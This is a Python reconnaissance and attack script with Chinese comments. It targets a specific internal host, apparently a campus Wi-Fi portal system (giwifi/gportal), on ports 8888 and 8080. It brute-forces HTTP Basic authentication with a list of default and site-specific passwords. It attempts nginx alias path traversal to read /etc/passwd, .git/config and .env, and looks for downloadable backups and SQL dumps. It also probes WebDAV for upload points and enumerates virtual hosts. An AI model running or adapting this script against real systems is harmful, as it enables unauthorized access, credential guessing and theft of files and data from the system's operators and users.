#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""probe8888.py —— 打那份总结里被写成「唯一未被探索」的两个入口。

为什么单独做这个：
  总结里写着「8888 的 /files 和 /api 返回 401，是唯一未被探索的入口」，
  结论又是「攻击面已穷尽」。这两句话是矛盾的 —— 401 是「要认证」，不是「打不动」。
  而且 8080 被判定为「有默认站点无 vhost」，没试 Host 头枚举。

本脚本覆盖：
  ① 401 的性质：哪一种是 Basic / Bearer / 跳转登录页 / nginx auth_basic
  ② Basic 认证字典（含这套系统自己可能用的名字）
  ③ nginx alias 目录穿越（/files 这种别名最容易出这个）
  ④ WebDAV PROPFIND（/files 很像文件服务）
  ⑤ 目录/文件补全
  ⑥ 8080 的 Host 头枚举（找 vhost）

纯标准库。默认每个请求间隔 0.35s，别打太快。

用法：
  python3 probe8888.py --base http://10.101.0.3
  python3 probe8888.py --base http://10.101.0.3 --only 8888
  python3 probe8888.py --base http://10.101.0.3 --only 8080
  python3 probe8888.py --base http://10.101.0.3 --creds   # 只跑 Basic 字典
"""

import argparse
import base64
import json
import sys
import time
import urllib.error
import urllib.error
import urllib.parse
import urllib.request

UA = ("Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36")

# 这套系统自己可能用的词，加上常见弱口令
PAIRS = [
    ("admin", "admin"), ("admin", "123456"), ("admin", "admin888"),
    ("admin", "password"), ("admin", "admin123"), ("root", "root"),
    ("root", "123456"), ("root", "toor"), ("test", "test"),
    ("giwifi", "giwifi"), ("giwifi", "123456"), ("gportal", "gportal"),
    ("gportal", "123456"), ("sdjsxy", "sdjsxy"), ("sdjsxy", "123456"),
    ("admin", "sdjsxy"), ("admin", "giwifi"), ("user", "user"),
    ("www", "www"), ("nginx", "nginx"), ("web", "web"),
]

FILES_PATHS = [
    "/files", "/files/", "/files/../", "/files/..", "/files/%2e%2e/",
    "/files/..%2f", "/files/%2e%2e%2f", "/files/....//",
    "/files/../etc/passwd", "/files/..%2f..%2f..%2fetc%2fpasswd",
    "/files/../../../../etc/passwd", "/files/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "/files/../index.php", "/files/../composer.json",
    "/files/../gportal/composer.json", "/files/../gportal/.gitignore",
    "/files/./", "/files//", "/files%2f", "/files/.", "/files/.git/config",
]

API_PATHS = [
    "/api", "/api/", "/api/v1", "/api/v1/", "/api/login", "/api/auth",
    "/api/token", "/api/user", "/api/status", "/api/health", "/api/config",
    "/api/v1/login", "/api/v1/user", "/api/doc", "/api/docs", "/swagger",
    "/api/../", "/api/%2e%2e/", "/api/../files", "/api/../../etc/passwd",
    "/api/index", "/api/data", "/api/list", "/api/export",
]

MISC_PATHS = [
    "/", "/index.html", "/index.php", "/nginx_status", "/status",
    "/.git/config", "/.git/HEAD", "/.env", "/phpinfo.php", "/server-status",
    "/files/backup.zip", "/files/gportal.zip", "/files/www.zip",
    "/files/gportal.sql", "/files/db.sql", "/files/backup.sql",
]

HOSTS = [
    "10.101.0.3", "localhost", "127.0.0.1", "gportal", "giwifi", "sdjsxy",
    "portal", "admin", "api", "files", "static", "www", "default",
]


class Probe(object):
    def __init__(self, base, delay=0.35, timeout=8, verbose=False):
        self.base = base.rstrip("/")
        self.delay = delay
        self.timeout = timeout
        self.verbose = verbose
        self.rows = []

    def req(self, path, method="GET", headers=None, data=None, host=None):
        url = path if path.startswith("http") else self.base + path
        h = {"User-Agent": UA, "Accept": "*/*", "Accept-Language": "zh-CN,zh;q=0.9"}
        if host:
            h["Host"] = host
        if headers:
            h.update(headers)
        body = data.encode() if isinstance(data, str) else data
        rq = urllib.request.Request(url, data=body, headers=h, method=method)
        if self.delay:
            time.sleep(self.delay)
        try:
            with urllib.request.urlopen(rq, timeout=self.timeout) as r:
                raw = r.read(600)
                return r.status, dict(r.headers), raw
        except urllib.error.HTTPError as e:
            try:
                raw = e.read(600)
            except Exception:
                raw = b""
            return e.code, dict(e.headers or {}), raw
        except Exception as e:
            if self.verbose:
                print("    [!] %s %s" % (path, e))
            return 0, {}, b""

    # ---------------- 401 性质判定 ----------------
    @staticmethod
    def classify(st, hdr, raw):
        h = {k.lower(): v for k, v in hdr.items()}
        wa = h.get("www-authenticate", "")
        body = raw.decode("utf-8", "replace")
        srv = h.get("server", "")
        if st == 401:
            if wa.lower().startswith("basic"):
                return "401-BASIC", "Basic 认证（可爆破） realm=%r" % wa
            if "bearer" in wa.lower():
                return "401-BEARER", "Bearer token（看有没有签发接口）"
            if wa:
                return "401-OTHER", wa
            return "401-NOHEADER", "401 但没 WWW-Authenticate（可能是应用层）"
        if st == 403:
            low = body.lower()
            # 先判 nginx：它给的是 HTML 片段，带 <center>/<html>/nginx 字样
            if "nginx" in low or "<center" in low or "<html" in low:
                return "403-NGINX", "nginx 层拒绝"
            # 应用层：极短纯文本 error: forbidden（你实测 18B）
            if "error: forbidden" in low or "forbidden" in low:
                return "403-APP", "应用层白名单（控制器存在）"
            return "403-OTHER", body[:60]
        if st == 404:
            if "not found" in body.lower() and len(raw) < 60:
                return "404-APP", "ThinkPHP 应用层 404"
            if "not found" in body.lower():
                return "404", "nginx/文件层 404"
            return "404", body[:60]
        if st == 200:
            # 关键：TP 的应用层 404 是「200 + 极短 not found!」，别当成真 200
            low = body.lower().strip()
            if len(raw) < 60 and ("not found" in low or low.startswith("error")):
                return "404-APP", "200 但内容是 %r（应用层 404）" % low[:30]
            return "200", "len=%d %s" % (len(raw), body[:60].replace("\n", " "))
        if st == 0:
            return "ERR", "连不上 / 超时"
        return str(st), body[:60].replace("\n", " ")

    def add(self, path, method="GET", headers=None, data=None, host=None, note=""):
        st, hdr, raw = self.req(path, method, headers, data, host)
        tag, detail = self.classify(st, hdr, raw)
        row = {"path": path, "method": method, "status": st, "tag": tag,
               "detail": detail, "host": host, "note": note}
        self.rows.append(row)
        mark = {"200": "+", "401-BASIC": "!", "401-BEARER": "!", "403-APP": ".",
                "403-NGINX": "."}.get(tag, " ")
        if tag in ("200", "401-BASIC", "401-BEARER", "401-OTHER", "401-NOHEADER",
                   "302", "301", "405", "207") or st not in (403, 404):
            print("  %s %-46s %3s %-12s %s"
                  % (mark, (path + (" [H:%s]" % host if host else ""))[:46],
                     st, tag, detail[:58]))
        return row

    # ---------------- 各阶段 ----------------
    def stage_fingerprint(self, port):
        print("\n== 端口 %d 指纹 ==" % port)
        st, hdr, raw = self.req("/")
        h = {k.lower(): v for k, v in hdr.items()}
        print("  Server: %s | Content-Type: %s | len=%d"
              % (h.get("server", "-"), h.get("content-type", "-"), len(raw)))
        for p in ("/files", "/api"):
            st, hdr, raw = self.req(p)
            h = {k.lower(): v for k, v in hdr.items()}
            print("  %-8s → %s  WWW-Authenticate=%r  Server=%r  len=%d"
                  % (p, st, h.get("www-authenticate", ""), h.get("server", ""), len(raw)))

    def stage_files(self):
        print("\n== /files 深挖（alias 穿越 + 文件补全）==")
        for p in FILES_PATHS:
            self.add(p)

    def stage_api(self):
        print("\n== /api 深挖 ==")
        for p in API_PATHS:
            self.add(p)
        print("  -- 方法枚举 --")
        for m in ("POST", "PUT", "PROPFIND", "OPTIONS", "HEAD"):
            self.add("/api", method=m)
        print("  -- PROPFIND（WebDAV）--")
        dav = ('<?xml version="1.0"?><d:propfind xmlns:d="DAV:">'
               '<d:prop><d:displayname/><d:getcontentlength/></d:prop></d:propfind>')
        self.add("/files/", method="PROPFIND",
                 headers={"Depth": "1", "Content-Type": "text/xml"}, data=dav)
        self.add("/", method="PROPFIND", headers={"Depth": "1",
                                                  "Content-Type": "text/xml"}, data=dav)

    def stage_misc(self):
        print("\n== 其它路径 ==")
        for p in MISC_PATHS:
            self.add(p)

    def stage_creds(self):
        print("\n== Basic 认证字典（只在确认是 401-BASIC 后再跑）==")
        hits = 0
        for u, p in PAIRS:
            tok = base64.b64encode(("%s:%s" % (u, p)).encode()).decode()
            st, hdr, raw = self.req("/files", headers={"Authorization": "Basic " + tok})
            if st not in (401,):
                print("  [+] %s:%s → %s  %s" % (u, p, st, raw[:60]))
                hits += 1
            if st == 401:
                # 再看 /api 是否同一套
                st2, _, raw2 = self.req("/api", headers={"Authorization": "Basic " + tok})
                if st2 not in (401,):
                    print("  [+] %s:%s (api) → %s  %s" % (u, p, st2, raw2[:60]))
                    hits += 1
        if not hits:
            print("  [-] 没命中。不是这几个口令，或者认证不在这一层")

    def stage_hosts(self, port):
        print("\n== Host 头枚举（找 vhost）==")
        base_st, _, base_raw = self.req("/")
        print("  基线 / → %s len=%d" % (base_st, len(base_raw)))
        for hh in HOSTS:
            st, hdr, raw = self.req("/", host=hh)
            diff = "" if (st == base_st and abs(len(raw) - len(base_raw)) < 20) else "  ← 差异"
            if st != base_st or abs(len(raw) - len(base_raw)) >= 20:
                print("  [+] Host: %-16s → %s len=%d%s" % (hh, st, len(raw), diff))
                self.rows.append({"path": "/", "host": hh, "status": st,
                                  "tag": "VHOST", "detail": "len=%d" % len(raw)})
        print("  （没有 [+] 行 = 确实没有 vhost，认了这个结论）")


def main():
    ap = argparse.ArgumentParser(description="8888 / 8080 未探索入口深挖")
    ap.add_argument("--base", required=True, help="例：http://10.101.0.3")
    ap.add_argument("--only", choices=["8888", "8080"], help="只打一个端口")
    ap.add_argument("--creds", action="store_true", help="只跑 Basic 字典")
    ap.add_argument("--host-enum", action="store_true", help="只跑 Host 头枚举")
    ap.add_argument("--delay", type=float, default=0.35)
    ap.add_argument("--json", default="", help="把结果写成 json")
    ap.add_argument("-v", "--verbose", action="store_true")
    a = ap.parse_args()

    ports = ["8888", "8080"] if not a.only else [a.only]
    for port in ports:
        base = a.base.rstrip("/")
        # 只换端口
        u = urllib.parse.urlsplit(base)
        netloc = u.hostname + ":" + port
        b = urllib.parse.urlunsplit((u.scheme or "http", netloc, u.path, "", ""))
        print("\n" + "=" * 78)
        print("目标 %s" % b)
        print("=" * 78)
        p = Probe(b, delay=a.delay, verbose=a.verbose)
        if a.creds:
            p.stage_creds()
        elif a.host_enum:
            p.stage_hosts(port)
        else:
            p.stage_fingerprint(int(port))
            if port == "8888":
                p.stage_files()
                p.stage_api()
                p.stage_misc()
            else:
                p.stage_misc()
            p.stage_hosts(port)
        if a.json:
            open(a.json, "w").write(json.dumps(p.rows, ensure_ascii=False, indent=2))
            print("\n结果已写入 %s" % a.json)

    print("\n" + "-" * 78)
    print("判读：")
    print("  401-BASIC  → 跑 --creds，或看 realm 是不是这套系统的名字")
    print("  200 + 内容 → 直接看内容，/files 要是能列目录，备份文件就在里面")
    print("  207        → WebDAV 已开，能 PUT 就是上传点")
    print("  VHOST      → 有隐形站点，按那个 Host 继续")


if __name__ == "__main__":
    main()
